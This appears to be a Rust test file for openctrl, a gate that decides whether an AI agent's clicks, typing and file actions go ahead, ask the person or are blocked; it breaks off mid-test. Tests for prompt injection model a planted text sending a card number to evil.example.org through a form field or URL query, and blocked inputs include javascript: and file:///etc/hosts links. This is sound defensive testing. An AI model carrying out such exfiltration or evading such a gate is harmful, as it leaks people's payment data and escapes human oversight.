//! Ways around the rules that a fresh reader of the code found. One test for each cause, with many names for it.

use super::case::*;
use crate::action::Action;
use crate::safety::Verdict;
use crate::screen::Role;

const SHOP: &str = "https://shop.example.com/cart";
const CHAT: &str = "https://chat.example.com/";

/// It sends, pays, deletes or changes access, so safe mode puts it before the person, too.
fn all_ask(cases: impl IntoIterator<Item = (String, Case)>) {
    all_become_questions(cases, true);
}

/// Without an order it goes back to the AI, and nobody is asked about it, also not in safe mode.
fn all_need_an_order(cases: impl IntoIterator<Item = (String, Case)>) {
    all_become_questions(cases, false);
}

fn all_become_questions(cases: impl IntoIterator<Item = (String, Case)>, is_sensitive: bool) {
    let mut count = 0;
    let missed = cases.into_iter().inspect(|_| count += 1);
    let missed = missed.filter_map(|(name, case)| match case.verdict() {
        Verdict::Ask(question) => {
            let kind = question.sensitive();
            let fits = kind.is_some() == is_sensitive;
            (!fits).then(|| format!("{name}: {}, in safe mode: {kind:?}", question.title))
        }
        _ => Some(format!("{name}: {}", case.answer())),
    });
    let missed: Vec<_> = missed.collect();
    assert!(count > 0);
    assert!(
        missed.is_empty(),
        "{} of {count} are not as they should be\n{}",
        missed.len(),
        missed.join("\n")
    );
}

fn all_go(cases: impl IntoIterator<Item = (String, Case)>) {
    let asked = cases
        .into_iter()
        .filter(|(_, case)| !matches!(case.verdict(), Verdict::Go(_)));
    let asked: Vec<_> = asked
        .map(|(name, case)| format!("{name}: {}", case.answer()))
        .collect();
    assert!(asked.is_empty(), "{}\n{}", asked.len(), asked.join("\n"));
}

const WARNINGS: [&str; 11] = [
    "You will be signed out of all devices.",
    "Empty the bin?",
    "Format drive D:?",
    "Turn off two-factor authentication?",
    "Cancel your appointment on Friday?",
    "Place a bid of $500?",
    "Delete 3 files? This cannot be undone.",
    "Pay $500 to Kim?",
    "Your plan renews for $9.99 each month.",
    "Do you want to sell 100 shares of ABC?",
    "This will end the call for everyone.",
];

/// They warn, and nobody can tell of what, or it is none of the four kinds that safe mode asks about.
const OTHER_WARNINGS: [&str; 3] = [
    "Are you sure?",
    "Do you want to go on without a backup?",
    "Your computer is going to restart.",
];

#[test]
fn a_warning_counts_whatever_the_button_is_called() {
    let buttons = [
        "OK",
        "Done",
        "Apply",
        "Got it",
        "Next",
        "Go",
        "Go ahead",
        "Go on",
        "Let\u{2019}s go",
        "Play",
        "New",
        "Copy",
        "Toggle",
        "Full",
        "Yes",
    ];
    let on_every_button = |text: &'static str| {
        buttons.map(|name| {
            let case = button(name).dialog(&[text, "Cancel", name]);
            (format!("{text} [{name}]"), case)
        })
    };
    all_ask(WARNINGS.into_iter().flat_map(on_every_button));
    all_need_an_order(OTHER_WARNINGS.into_iter().flat_map(on_every_button));
}

#[test]
fn a_warning_counts_whatever_the_button_is_made_of() {
    let roles = [
        Role::Button,
        Role::Link,
        Role::MenuItem,
        Role::Tab,
        Role::Text,
        Role::Heading,
        Role::Row,
        Role::Cell,
        Role::Image,
        Role::Group,
        Role::Other,
    ];
    let names = ["Yes, please", "OK", "Get rid of it", "Let\u{2019}s go"];
    let pairs = roles
        .into_iter()
        .flat_map(|role| names.map(|name| (role, name)));
    all_ask(pairs.flat_map(|(role, name)| {
        let texts = ["Delete 3 files? This cannot be undone.", "Cancel", name];
        [
            (format!("{role:?} {name}"), press(role, name).dialog(&texts)),
            (
                format!("{role:?} {name} in a page"),
                press(role, name).on(SHOP).around(&texts).certain(),
            ),
        ]
    }));
}

#[test]
fn the_way_out_of_a_warning_does_not_ask() {
    let names = [
        "Cancel",
        "Not now",
        "No, thanks",
        "Keep both",
        "Keep it",
        "Show details",
        "Learn more",
        "Help",
        "Go back",
        "Don\u{2019}t delete",
        "Dismiss",
        "Close",
    ];
    all_go(names.map(|name| {
        let case = button(name).dialog(&["Delete 3 files? This cannot be undone.", "Delete", name]);
        (name.into(), case)
    }));
}

#[test]
fn a_question_for_something_to_fill_in_is_no_warning() {
    for text in [
        "What is your name?",
        "How many people are coming?",
        "Where should we save the file?",
        "The export is ready.",
        "Step 2 of 4",
    ] {
        all_go([
            (
                text.into(),
                button("Next")
                    .on(SHOP)
                    .around(&[text, "Name", "Next"])
                    .certain(),
            ),
            (text.into(), button("OK").dialog(&[text, "OK"])),
        ]);
    }
}

/// Many shops build their buttons from plain text, and a page can call anything a tab.
#[test]
fn on_a_page_a_paying_name_counts_on_every_kind_of_control() {
    let names = [
        "Pay $49.99",
        "$49.99",
        "Place order \u{b7} \u{20b9}2,499",
        "Place order",
        "Buy now",
        "Place your order and pay",
        "Send message to everyone",
        "Delete account",
        "Jetzt kaufen",
    ];
    let roles = [
        Role::Button,
        Role::Link,
        Role::Text,
        Role::Heading,
        Role::Cell,
        Role::Row,
        Role::Tab,
        Role::PopUpButton,
        Role::Image,
        Role::Group,
        Role::Other,
    ];
    let pairs = names
        .into_iter()
        .flat_map(|name| roles.map(|role| (role, name)));
    let cases = |(role, name)| (format!("{role:?} {name}"), press(role, name).on(SHOP));
    all_ask(pairs.map(cases));
    // It needs the order, and the page that it opens has the button that pays.
    all_need_an_order(roles.map(|role| cases((role, "Proceed to checkout"))));
}

#[test]
fn a_name_that_only_tells_something_does_not_ask() {
    let link = |name: &str| (name.to_owned(), press(Role::Link, name).on(SHOP));
    all_go(
        [
            "Best phones to buy in 2026",
            "How to pay",
            "Where to buy",
            "Order history",
            "View your orders",
            "What happens when you delete an account",
            "Returns and refunds",
            "News from the order of the phoenix",
        ]
        .map(link),
    );
    all_go([
        ("tab".into(), press(Role::Tab, "Buy shoes - Shop").on(SHOP)),
        (
            "row".into(),
            press(Role::Row, "Payment received from Sam").on(SHOP),
        ),
        ("text".into(), press(Role::Text, "Buy milk")),
    ]);
}

#[test]
fn paying_words_count_anywhere_in_the_name_of_a_button() {
    let names = [
        "Quick buy",
        "Quick Pay",
        "Express Pay",
        "Pre-order",
        "Preorder now",
        "Reorder",
        "Order 2 items",
        "Finish order",
        "Order again",
        "Go Premium",
        "Start membership",
        "End subscription",
        "End membership",
        "Disable account",
        "Accept offer",
        "Exit position",
        "Auto-pay",
        "Jetzt kaufen",
        "Click to buy",
        "Tap to pay",
        "One-tap purchase",
        "Yes, order it",
        "Place a bid",
        "Make an offer",
        "Claim offer",
    ];
    all_ask(names.map(|name| (name.into(), button(name).on(SHOP))));
    all_ask([("Auto-pay".into(), press(Role::Switch, "Auto-pay").on(SHOP))]);
}

#[test]
fn words_about_an_order_that_order_nothing_do_not_ask() {
    let names = [
        "Sort order",
        "Order history",
        "Order by date",
        "View order",
        "View order details",
        "Track order",
        "Track my order",
        "Order details",
        "Order number",
        "Copy order number",
        "Print order",
        "Purchase history",
        "Show purchases",
        "Search orders",
        "Ways to pay",
        "Find an order",
        "Reverse order",
        "Tab order",
    ];
    all_go(names.map(|name| (name.into(), button(name).on(SHOP))));
}

const CHAT_FIELDS: [&str; 16] = [
    "Aa",
    "Type here",
    "Type here\u{2026}",
    "Enter text",
    "Text",
    "Write to Sam",
    "Compose",
    "What\u{2019}s happening?",
    "Input",
    "Rich text editor",
    "Type something",
    "Talk to Sam",
    "Say hi",
    "Prompt",
    "Ask me anything",
    "Message",
];

/// Nobody can know what Return does in a field that is called like this, and in a chat it sends.
#[test]
fn return_asks_where_it_could_send() {
    let roles = [Role::TextArea, Role::Group, Role::Other];
    let places = CHAT_FIELDS
        .into_iter()
        .flat_map(|name| roles.map(|role| (role, name)));
    all_ask(places.flat_map(|(role, name)| {
        let native = |case: Case| {
            let case = case.app("Chat", "com.example.chat").titled("Sam");
            case.around(&["Sam", "Lunch?", "I quit"])
        };
        // Anybody can write this word into a chat. Only a field of its own makes a mail of it.
        let talk = ["What is the subject of your talk?", "Subject: hello"];
        let typed = typing(role, name, "I quit\n");
        let pressed = key("return", role, name).holding("I quit");
        [
            (format!("{role:?} {name}, typed"), typed.clone().on(CHAT)),
            (
                format!("{role:?} {name}, pressed"),
                pressed.clone().on(CHAT),
            ),
            (
                format!("{role:?} {name}, typed below such a word"),
                typed.clone().on(CHAT).around(&talk),
            ),
            (
                format!("{role:?} {name}, pressed below such a word"),
                native(pressed.clone()).around(&talk),
            ),
            (format!("{role:?} {name}, typed in an app"), native(typed)),
            (
                format!("{role:?} {name}, pressed in an app"),
                native(pressed),
            ),
        ]
    }));
}

#[test]
fn return_only_begins_a_line_where_people_write_texts() {
    all_go([
        (
            "notes".into(),
            typing(Role::TextArea, "", "Milk\nBread").around(&["Shopping", "Milk"]),
        ),
        (
            "text editor".into(),
            key("return", Role::TextArea, "")
                .app("Texts", "com.apple.TextEdit")
                .around(&["Dear Sam"]),
        ),
        (
            "description".into(),
            typing(Role::TextArea, "Description", "One\nTwo")
                .on(SHOP)
                .around(&["Title", "Description", "Save"]),
        ),
        (
            "new line in a chat".into(),
            key("shift return", Role::TextArea, "Message").on(CHAT),
        ),
        (
            "search in a chat".into(),
            key("return", Role::TextField, "Search").on(CHAT),
        ),
    ]);
}

#[test]
fn a_messenger_asks_for_every_message() {
    let roles = [Role::TextArea, Role::TextField, Role::Group, Role::Other];
    let names = [
        "Write a message\u{2026}",
        "Broadcast",
        "Aa",
        "Type here",
        "Notes",
        "Description",
        "",
    ];
    let places = names
        .into_iter()
        .flat_map(|name| roles.map(|role| (role, name)));
    all_ask(places.map(|(role, name)| {
        let case = typing(role, name, "I quit\n").app("Chat", "com.tdesktop.telegram");
        let case = case.titled("Sam").said("send \"I quit\" to Sam");
        (format!("{role:?} {name:?}"), case)
    }));
}

const PRIVATE_APP: &str = "com.tdesktop.telegram";

/// They belong to the system like its questions about passwords. Calling a restart off, or closing a message, gives nothing away.
#[test]
fn the_person_can_close_a_window_of_the_system_that_asks_for_nothing_private() {
    let chosen = |mut case: Case, app: (&str, &str), around: &[&str]| {
        case.told.chose_it = true;
        case.app(app.0, app.1).dialog(around).said("click it")
    };
    let ends = ("loginwindow", "com.apple.loginwindow");
    let restarts = [
        "If you do nothing, the computer will restart automatically in 60 seconds.",
        "Cancel",
        "Restart",
    ];
    let says = ("CoreServicesUIAgent", "com.apple.coreservices.uiagent");
    let gone = [
        "The application \u{201c}Notes\u{201d} is not open anymore.",
        "OK",
    ];
    let escape = || key("escape", Role::Group, "");
    all_go([
        ("cancel".into(), chosen(button("Cancel"), ends, &restarts)),
        ("escape".into(), chosen(escape(), ends, &restarts)),
        ("ok".into(), chosen(button("OK"), says, &gone)),
        ("escape there".into(), chosen(escape(), says, &gone)),
        (
            "with help".into(),
            chosen(button("OK"), says, &[gone[0], "OK", "Help"]),
        ),
    ]);
    let others = [
        chosen(button("Restart"), ends, &restarts),
        chosen(key("return", Role::Group, ""), ends, &restarts),
        chosen(key("main escape", Role::Group, ""), ends, &restarts),
        chosen(press(Role::Link, "Cancel"), ends, &restarts),
        // Nobody chose it.
        button("Cancel").app(ends.0, ends.1).said("click cancel"),
        // Another process, and a real question
        chosen(
            button("Cancel"),
            ("SecurityAgent", "com.apple.SecurityAgent"),
            &restarts,
        ),
        chosen(button("Open"), says, &gone),
        chosen(button("OK"), says, &[gone[0], "OK", "Move to Trash"]),
        chosen(
            button("OK"),
            says,
            &["Are you sure you want to open it?", "OK"],
        ),
        chosen(button("OK"), says, &gone).read_in_part(),
        chosen(escape(), says, &["Are you sure you want to open it?", "OK"]),
        // Nobody knows what it can be answered with.
        chosen(escape(), says, &gone[..1]),
    ];
    for case in others {
        let verdict = case.verdict();
        assert!(matches!(verdict, Verdict::Never(_)), "{case:?}");
    }
}

/// The owner's decision: whoever speaks to openctrl gets no question about their own chats, and no app that is "private".
#[test]
fn every_chat_app_and_site_is_open_to_the_person() {
    let there = |case: Case| case.app("Chat", PRIVATE_APP);
    let on_it = |case: Case| case.on("https://web.telegram.org/k/");
    for words in ["open Chat", "what is new?", "sum up this page"] {
        for read in [false, true] {
            let cases = [
                start("Chat", PRIVATE_APP),
                open("https://web.telegram.org/k/"),
                there(scroll()),
                on_it(scroll()),
                there(press(Role::Row, "Sam")),
                on_it(press(Role::Row, "Sam")),
            ];
            for case in cases {
                let case = case.said(words);
                // Only opening and looking, because a text can ask for the rest.
                let is_led = read && matches!(case.action, Action::Press(_));
                let case = if read && !is_led {
                    case.after_reading()
                } else {
                    case
                };
                assert!(!matches!(case.verdict(), Verdict::Never(_)), "{case:?}");
                assert!(!case.answer().contains("Allow"), "{case:?}");
            }
        }
    }
    all_go([
        ("app".into(), start("Chat", PRIVATE_APP).said("open Chat")),
        (
            "unnamed".into(),
            start("Chat", PRIVATE_APP).said("write to Sam"),
        ),
        (
            "site".into(),
            open("https://web.telegram.org/k/").said("open my chats"),
        ),
        ("in it".into(), there(scroll()).said("scroll down")),
        ("on it".into(), on_it(scroll()).said("scroll down")),
    ]);
    // What goes out there is judged like everywhere else.
    all_ask([(
        "every message".into(),
        there(typing(Role::TextArea, "Message", "hi\n"))
            .titled("Sam")
            .said("send \"hi\" to Sam"),
    )]);
}

#[test]
fn a_chat_app_stays_closed_to_a_coding_agent_until_it_is_allowed() {
    let app = || start("Chat", PRIVATE_APP);
    let site = || open("https://web.telegram.org/k/");
    let there = || scroll().app("Chat", PRIVATE_APP);
    let other = "org.whispersystems.signal-desktop";
    let cases = [
        app().agent(),
        site().agent(),
        there().agent(),
        scroll().on("https://web.telegram.org/k/").agent(),
        // Another one was allowed.
        site().agent_uses(PRIVATE_APP),
        scroll().app("Chat", other).agent_uses(PRIVATE_APP),
        // That opens nothing else.
        start("Bank", "com.apple.Passwords").agent_uses("com.apple.Passwords"),
    ];
    for case in cases {
        assert!(
            matches!(case.verdict(), Verdict::Never(_)),
            "{case:?}\n{}",
            case.answer()
        );
    }
    all_go([
        ("app".into(), app().agent_uses(PRIVATE_APP)),
        ("in it".into(), there().agent_uses(PRIVATE_APP)),
        (
            "on it".into(),
            scroll()
                .on("https://web.telegram.org/k/")
                .agent_uses("web.telegram.org"),
        ),
    ]);
}

#[test]
fn a_file_is_not_dropped_just_anywhere() {
    let onto = [
        (Role::Group, "Drag & drop a document"),
        (Role::Image, "Your ID"),
        (Role::Row, "Shared with everyone"),
        (Role::Row, "Public"),
        (Role::Tab, "Team"),
    ];
    all_ask(onto.map(|(role, name)| {
        let case = drag(Role::Row, "tax-2026.pdf", role, name).on(SHOP);
        (name.into(), case.after_reading())
    }));
    all_ask([
        (
            "page".into(),
            drag(Role::Image, "passport.pdf", Role::Group, "Drop zone").on(SHOP),
        ),
        (
            "messenger".into(),
            drag(Role::Row, "passport.pdf", Role::Group, "Sam")
                .app("Chat", "com.tdesktop.telegram"),
        ),
    ]);
    all_go([(
        "board".into(),
        drag(Role::Row, "Lunch", Role::List, "Friday").on(SHOP),
    )]);
}

/// A planted text can ask the AI for the card number that the person wrote for another site.
#[test]
fn what_the_ai_must_not_see_is_filled_in_only_where_the_person_wanted_it() {
    let card = ["4111", "1111", "1111", "1111"].join(" ");
    let words = format!("buy the blue mug on shop.example.com with my card {card}");
    let fills = |case: Case| case.said(&words).secret().after_reading();
    let field = || typing(Role::TextField, "Your comment", &card);
    all_need_an_order([
        (
            "typed".into(),
            fills(field().on("https://evil.example.org/")),
        ),
        (
            "set".into(),
            fills(set(Role::TextField, "Your comment", &card).on("https://evil.example.org/")),
        ),
        (
            "nothing read".into(),
            field()
                .on("https://evil.example.org/")
                .said(&words)
                .secret(),
        ),
        (
            "inner page".into(),
            fills(field().on(SHOP).inside("https://evil.example.org/")),
        ),
        ("another app".into(), fills(field())),
    ]);
    all_go([
        ("where it belongs".into(), fills(field().on(SHOP))),
        (
            "inner page of it".into(),
            fills(field().on(SHOP).inside("https://pay.shop.example.com/")),
        ),
    ]);
    let Verdict::Ask(question) = fills(field().on("https://evil.example.org/")).verdict() else {
        panic!("no question")
    };
    assert!(
        question.title.contains("evil.example.org"),
        "{}",
        question.title
    );
    assert!(question.danger);
}

#[test]
fn a_page_inside_a_page_is_judged_as_well() {
    let field = |inner: &str| {
        typing(Role::TextField, "Card number", "1")
            .on(SHOP)
            .inside(inner)
    };
    let never = |case: Case| matches!(case.verdict(), Verdict::Never(_));
    assert!(never(field("https://secure.chase.com/pay")));
    assert!(never(
        field("https://news.example.com/").inside("https://www.paypal.com/checkout")
    ));
    assert!(!never(field("https://news.example.com/")));
    let mut unreadable = field("https://news.example.com/");
    unreadable
        .target
        .inner_pages
        .push(Err(crate::screen::Unreadable));
    assert!(never(unreadable));
}

#[test]
fn a_message_that_was_not_read_to_the_end_is_not_sent_without_a_question() {
    let send = || {
        let case = button("Send").app("Chat", "com.example.chat").titled("Sam");
        case.around(&["Sam", "See you at 5", "Send"])
            .said("send \"See you at 5\" to Sam")
    };
    assert_eq!(send().answer(), "go");
    all_ask([("read in part".into(), send().read_in_part())]);
}

/// Names of tools in a window with a text in it. The text must not decide about them either.
#[test]
fn the_tools_beside_a_document_do_not_ask() {
    let names = [
        "Checklist",
        "Table",
        "Center",
        "Bullets",
        "Heading 1",
        "Archive",
        "Inbox",
        "Star",
        "Style",
        "Comments",
        "Save",
        "Page 2",
    ];
    all_go(names.map(|name| {
        let texts = [("Text", "Will you delete the old plan? It costs $20.")];
        (
            name.into(),
            button(name)
                .titled("Plan")
                .around(&["Plan", name])
                .fields(&texts),
        )
    }));
    all_ask([(
        "a form that says it is one".into(),
        button("Launch campaign")
            .on(SHOP)
            .around(&["Budget", "Launch campaign"])
            .certain(),
    )]);
}

#[test]
fn a_text_that_begins_like_an_address_is_only_a_text() {
    for text in ["About:\nWe are a team", "Data:\n- one", "File:\nbudget"] {
        let case = typing(Role::TextArea, "Description", text).on(SHOP);
        assert_eq!(case.answer(), "go", "{text}");
    }
    for text in [
        "javascript:\nalert(1)",
        "file:///etc/hosts",
        "data:text/html,x",
    ] {
        let case = typing(Role::TextField, "Link", text).on(SHOP);
        assert!(matches!(case.verdict(), Verdict::Never(_)), "{text}");
    }
}

#[test]
fn a_question_names_the_most_serious_thing() {
    for (text, name, title) in [
        (
            "Do you want to trust us? You will pay $500.",
            "Yes",
            "Pay $500?",
        ),
        (
            "Do you want to sell 100 shares of ABC?",
            "Yes",
            "Sell 100 shares of ABC?",
        ),
        (
            "Trust this computer? This will permanently delete 3 files.",
            "OK",
            "Delete 3 files?",
        ),
        (
            "Your order of 3 items will be paid with your card.",
            "OK",
            "Buy this?",
        ),
        ("You will be signed out of all devices.", "OK", "Sign out?"),
        ("Are you sure?", "OK", "Press \u{201c}OK\u{201d}?"),
    ] {
        let Verdict::Ask(question) = button(name).dialog(&[text, "Cancel", name]).verdict() else {
            panic!("{text}")
        };
        assert_eq!(question.title, title);
        assert!(question.about.contains(text), "{}", question.about);
    }
}

#[test]
fn a_command_for_what_is_selected_says_what_that_is() {
    let trash = || {
        menu(&["File", "Move to Trash"])
            .app("Files", "com.apple.finder")
            .titled("Today")
    };
    let question = |case: Case| match case.verdict() {
        Verdict::Ask(question) => (question.title, question.about),
        _ => panic!("{}", case.answer()),
    };
    assert_eq!(
        question(trash().selected(&["letter.txt"])).0,
        "Move to Trash \u{201c}letter.txt\u{201d}?"
    );
    let (title, about) = question(trash().selected(&["letter.txt", "photo.png", "plan.pdf"]));
    assert_eq!(title, "Move to Trash: 3 items?");
    assert!(about.contains("letter.txt\nphoto.png\nplan.pdf"), "{about}");
    let (_, about) = question(trash().selected(&["letter.txt", ""]));
    assert!(about.contains("no name"), "{about}");
    // The same by key, where the control with the focus may be only a date in the row.
    let pressed = key("main backspace", Role::Row, "")
        .holding("Today")
        .selected(&["letter.txt"]);
    assert_eq!(question(pressed).0, "Delete \u{201c}letter.txt\u{201d}?");
    // A button in a toolbar does it to the same things.
    let pressed = button("Delete")
        .app("Files", "com.example.files")
        .selected(&["letter.txt", "photo.png"]);
    let (title, about) = question(pressed);
    assert_eq!(title, "Delete: 2 items?");
    assert!(about.contains("letter.txt\nphoto.png"), "{about}");
    // But one in a row belongs to its row.
    let in_row = button("Delete")
        .app("Files", "com.example.files")
        .row("plan.pdf")
        .selected(&["letter.txt"]);
    assert_eq!(question(in_row).0, "Delete \u{201c}plan.pdf\u{201d}?");
    // Without a name, the content is all there is.
    let nameless = key("main backspace", Role::Cell, "").holding("photo.png");
    assert!(question(nameless).0.contains("photo.png"));
}

/// A drawing has the name of its file. "Delete “Shop”?" for one box in it would be a wrong alarm, and a yes to it a yes to more.
#[test]
fn deleting_something_in_a_drawing_does_not_ask_about_the_whole_drawing() {
    let question = |case: Case| match case.verdict() {
        Verdict::Ask(question) => question,
        _ => panic!("{}", case.answer()),
    };
    let sheet = |name| {
        let mut sheet = control(Role::Image, name);
        sheet.free = draw("").target.control.unwrap().free;
        sheet
    };
    for (area, title) in [
        (sheet("Shop"), "Something else"),
        (sheet(""), "Shop"),
        (control(Role::Group, "Shop"), "Shop \u{2014} Edited"),
        (control(Role::Image, "Shop"), "Shop - Sketches"),
        (control(Role::Group, "Shop - Plan"), "Shop - Plan"),
    ] {
        let case = key("backspace", area.role, "").with(area).titled(title);
        let asked = question(case);
        assert_eq!(asked.title, "Delete what is selected here?");
        assert_eq!(asked.deletes, None);
    }
    // Here the name is the one of the thing itself.
    let photo = key("backspace", Role::Image, "Beach").titled("Holidays");
    assert_eq!(question(photo).title, "Delete \u{201c}Beach\u{201d}?");
    // And here the app says what it is.
    let shape = key("backspace", Role::Image, "").with(sheet("Shop"));
    let shape = shape.titled("Shop").selected(&["Box 3"]);
    assert_eq!(question(shape).title, "Delete \u{201c}Box 3\u{201d}?");
}

/// A new line in the chat must not change the question, or a yes would never count there.
#[test]
fn the_question_for_a_message_shows_what_goes_out_and_not_the_whole_chat() {
    let send = |history: &[&str]| {
        let case = button("Send")
            .app("Chat", "com.example.chat")
            .titled("Friends");
        let case = case
            .around(history)
            .fields(&[("To", "Kim"), ("Message", "See you at 5")]);
        match case.verdict() {
            Verdict::Ask(question) => question.about,
            _ => panic!("no question"),
        }
    };
    let quiet = send(&["Lunch?", "Send"]);
    assert!(
        quiet.contains("Kim") && quiet.contains("See you at 5"),
        "{quiet}"
    );
    assert!(!quiet.contains("Lunch?"), "{quiet}");
    assert_eq!(quiet, send(&["Lunch?", "Anybody there?", "Send"]));
    let with_file = send(&["Lunch?", "budget.pdf", "Send"]);
    assert!(with_file.contains("budget.pdf"), "{with_file}");
}

/// Everybody can press these, so the rules must not depend on who asks.
#[test]
fn a_coding_agent_gets_no_easier_answer() {
    let cases = ["Pay $49.99", "Quick buy", "Send message to everyone"];
    all_ask(cases.map(|name| (name.into(), press(Role::Text, name).on(SHOP).agent())));
    let action = Action::Press(ID);
    assert_eq!(press(Role::Text, "Pay $49.99").action, action);
}

#[test]
fn the_usual_names_for_it_ask() {
    let names = [
        "Repost",
        "Retweet",
        "Tweet",
        "Reblog",
        "Email everyone",
        "Email invoice",
        "Mail to all",
        "Fax",
        "GPay",
        "PayPal",
        "UPI",
        "Move funds",
        "Swap tokens",
        "Gift",
        "Go long",
        "Go short",
        "Square off",
        "Exit all",
        "Mint",
        "Take offer",
        "Easy apply",
        "Quick apply",
        "Unpublish",
        "Take down",
        "Nuke",
        "Unregister",
        "Decommission",
        "Enable remote access",
        "Let them in",
        "Admit",
        "Admit all",
        "Go publish",
        "Start my plan",
        "Stop plan",
        "Merge",
        "Unlink device",
        "Rollback",
        "Roll back",
    ];
    all_ask(names.map(|name| (name.into(), button(name))));
    let others = ["Start recording", "Stop server", "Stop instance"];
    all_need_an_order(others.map(|name| (name.into(), button(name))));
}

#[test]
fn what_only_looks_like_one_of_them_does_not_ask() {
    let names = [
        "Merge cells",
        "Merge and center",
        "Gift ideas",
        "Release notes",
        "Mint green",
        "Exit full screen",
        "Email",
        "Mail",
        "Reply later",
        "Go home",
        "Go to page 2",
    ];
    all_go(names.map(|name| (name.into(), button(name))));
}

#[test]
fn a_button_that_repeats_the_question_is_no_way_out() {
    let dialogs = [
        ("Stop sharing?", "Stop"),
        ("This costs $99.", "Use this card"),
        (
            "\u{201c}Foo\u{201d} is an app downloaded from the Internet. Are you sure you want to open it?",
            "Open",
        ),
    ];
    let asks = |(text, name): (&str, &str)| {
        let case = button(name).dialog(&[text, "Cancel", name]);
        (format!("{text} [{name}]"), case)
    };
    all_ask(dialogs.map(asks));
    let only_stops = [
        ("Stop the backup? The disk may be damaged.", "Stop"),
        ("Abort the update? The device may not start.", "Abort"),
        ("Do you want to stop the server?", "Stop"),
    ];
    all_need_an_order(only_stops.map(asks));
    let harmless = [
        ("Delete 3 files? This cannot be undone.", "Stop"),
        ("Do you want to save the changes you made?", "Save"),
        ("Where do you want to put it?", "Choose"),
    ];
    all_go(harmless.map(asks));
}

#[test]
fn what_the_ai_must_not_see_does_not_leave_in_an_address() {
    let card = ["4111", "1111", "1111", "1111"].join("");
    let words = format!("buy the blue mug on shop.example.com with my card {card}");
    let opens = |address: &str| open(&format!("{address}?c={card}")).said(&words).secret();
    all_ask([
        ("unknown site".into(), opens("https://evil.example.org/")),
        (
            "agreed site".into(),
            opens("https://evil.example.org/").agreed("evil.example.org"),
        ),
    ]);
    // Nothing has left yet.
    all_need_an_order([(
        "address bar".into(),
        typing(Role::TextField, "Address and search bar", &card)
            .on(SHOP)
            .said(&words)
            .secret(),
    )]);
    all_go([("named site".into(), opens("https://shop.example.com/pay"))]);
}

#[test]
fn a_search_does_not_ask_after_something_was_read() {
    let search = |case: Case| case.said("find a recipe for pancakes").after_reading();
    let bar = "Address and search bar";
    all_go([
        (
            "opened".into(),
            search(open("https://www.google.com/search?q=pancake+recipe")),
        ),
        (
            "opened elsewhere".into(),
            search(open("https://duckduckgo.com/?q=pancake+recipe")),
        ),
        (
            "typed".into(),
            search(typing(Role::TextField, bar, "pancake recipe").on("https://news.example.org/")),
        ),
    ]);
    all_need_an_order([
        (
            "leads on".into(),
            search(open(
                "https://www.google.com/url?q=https://evil.example.org",
            )),
        ),
        (
            "another site".into(),
            search(open("https://evil.example.org/search?q=pancake+recipe")),
        ),
    ]);
}

#[test]
fn a_yes_to_typing_on_a_site_counts_for_the_rest_of_the_form() {
    let types = |text: &str| {
        typing(Role::TextField, "City", text)
            .on("https://forms.example.org/")
            .said("fill in this form for me")
            .after_reading()
    };
    let host = "forms.example.org";
    all_need_an_order([
        ("before".into(), types("Berlin")),
        // Whoever lets the site open has not seen what is typed there.
        (
            "after a yes to open it".into(),
            types("Berlin").agreed(host),
        ),
        (
            "a letter".into(),
            types(&"word ".repeat(60)).agreed_to_type(host),
        ),
        (
            "a page inside it".into(),
            types("Berlin")
                .agreed_to_type(host)
                .inside("https://evil.example.org/"),
        ),
    ]);
    all_go([("after".into(), types("Berlin").agreed_to_type(host))]);
}

#[test]
fn text_goes_back_to_where_it_was_read_and_nowhere_else_without_a_question() {
    let page = || typing(Role::TextField, "City", "Berlin").on("https://forms.example.org/");
    let note = || typing(Role::TextArea, "Note", "Berlin").app("Notes", "com.example.notes");
    all_go([
        (
            "same page".into(),
            page().after_reading_in("forms.example.org"),
        ),
        (
            "same app".into(),
            note().after_reading_in("com.example.notes"),
        ),
    ]);
    all_need_an_order([
        (
            "another page".into(),
            page().after_reading_in("mail.example.org"),
        ),
        (
            "another app".into(),
            note().after_reading_in("com.example.mail"),
        ),
        (
            "both".into(),
            page()
                .after_reading_in("forms.example.org")
                .after_reading_in("com.example.mail"),
        ),
        (
            "a page inside it".into(),
            page()
                .inside("https://evil.example.org/")
                .after_reading_in("forms.example.org"),
        ),
        ("nobody knows where".into(), page().after_reading()),
    ]);
}

const MAC_FILES: &str = "com.apple.finder";
const WINDOWS_FILES: &str = "explorer.exe";

fn in_files(id: &str, case: Case) -> Case {
    case.app("Files", id).titled("Downloads")
}

/// Every way to open what is selected in a file manager.
fn ways_to_open(id: &str, file: &str) -> Vec<(String, Case)> {
    let ways = [
        ("File > Open", menu(&["File", "Open"])),
        ("Open in the context menu", press(Role::MenuItem, "Open")),
        ("Open in the toolbar", button("Open")),
        ("Launch", button("Launch")),
        (
            "main o in the list",
            key("main o", Role::List, "Items View"),
        ),
        (
            "main o from the menu",
            key("main o", Role::List, "Items View").means(&["File", "Open"]),
        ),
        ("main down", key("main down", Role::List, "Items View")),
        (
            "Return in the list",
            key("return", Role::List, "Items View"),
        ),
        (
            "Return in a group",
            key("return", Role::Group, "Search results"),
        ),
        ("Return on a date", key("return", Role::Cell, "Today")),
        (
            "Open With",
            menu(&["File", "Open With", "Other app.app (default)"]),
        ),
        (
            "Open with a name",
            press(Role::MenuItem, "Open with Other app"),
        ),
        (
            "an app below Open With",
            press(Role::MenuItem, "Other app.app"),
        ),
    ];
    let told = |way: &str| format!("{file}: {way}");
    let selected = ways.map(|(way, case)| (told(way), case.selected(&[file])));
    let clicked = [
        ("double click", double_click(Role::Row, file)),
        ("double click on a picture", double_click(Role::Image, file)),
        (
            "double click on a date",
            double_click(Role::Cell, "Today").row(file),
        ),
        (
            "double click on the name",
            double_click(Role::TextField, "").holding(file),
        ),
        ("Return on the row", key("return", Role::Row, file)),
        ("Return on a picture", key("return", Role::Image, file)),
    ];
    let clicked = clicked.map(|(way, case)| (told(way), case));
    let all = selected.into_iter().chain(clicked);
    all.map(|(way, case)| (way, in_files(id, case))).collect()
}

/// Opening a program starts it, and the person who said no to a double click would not get a second question.
#[test]
fn a_program_asks_whichever_way_it_is_opened() {
    let programs = [
        (MAC_FILES, "install.command"),
        (MAC_FILES, "backup.sh Today at 10:00 3 KB Shell script"),
        (WINDOWS_FILES, "setup.exe"),
        (WINDOWS_FILES, "my invoice.js"),
    ];
    let ways = |(id, file)| ways_to_open(id, file);
    all_ask(programs.into_iter().flat_map(ways));
    let ways = |(id, file)| {
        let ways = ways_to_open(id, file).into_iter();
        ways.map(|(way, case)| (way, case.after_reading().agent()))
    };
    all_ask(programs.into_iter().flat_map(ways));
}

#[test]
fn a_folder_or_a_document_opens_without_a_question_whichever_way() {
    let things = [
